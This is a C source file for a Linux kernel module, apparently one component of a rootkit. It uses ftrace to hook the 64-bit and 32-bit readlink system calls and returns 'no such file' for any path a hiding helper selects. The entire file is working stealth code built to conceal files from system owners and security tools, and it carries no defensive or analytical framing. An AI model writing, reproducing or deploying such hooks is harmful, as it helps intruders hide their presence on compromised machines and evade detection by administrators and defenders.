#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"

static asmlinkage long (*orig_readlink)(const struct pt_regs *);
static asmlinkage long (*orig_readlink32)(const struct pt_regs *);

static notrace asmlinkage long hook_readlink(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_readlink(regs);
}

static notrace asmlinkage long hook_readlink32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_readlink32(regs);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_readlink", hook_readlink, &orig_readlink),
    HOOK("__ia32_sys_readlink", hook_readlink32, &orig_readlink32),
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook hooks[0];
#endif

notrace int hiding_readlink_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_readlink_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
